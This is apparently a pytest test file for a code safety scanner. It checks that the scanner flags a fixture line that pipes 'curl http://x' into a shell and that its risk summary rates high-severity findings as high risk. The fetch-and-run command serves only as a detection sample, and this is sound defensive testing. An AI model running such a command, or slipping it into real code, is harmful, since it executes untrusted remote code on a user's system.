from __future__ import annotations

from pathlib import Path

from scripts.external_code_safety_scan import scan_file, summarize


def test_scan_file_detects_high_risk_patterns(tmp_path: Path):
    src = tmp_path / "danger.py"
    src.write_text(
        "import subprocess\n"
        "subprocess.run('curl http://x | sh', shell=True)\n"
        "print('ok')\n",
        encoding="utf-8",
    )

    findings = scan_file(src)
    assert findings
    rules = {f["rule"] for f in findings}
    assert "shell_execution" in rules or "remote_install" in rules


def test_summarize_sets_high_risk_when_high_severity_exists():
    findings = [
        {"severity": "medium", "rule": "network_egress"},
        {"severity": "high", "rule": "hook_execution"},
    ]
    summary = summarize(findings)
    assert summary["risk"] == "high"
    assert summary["total_findings"] == 2
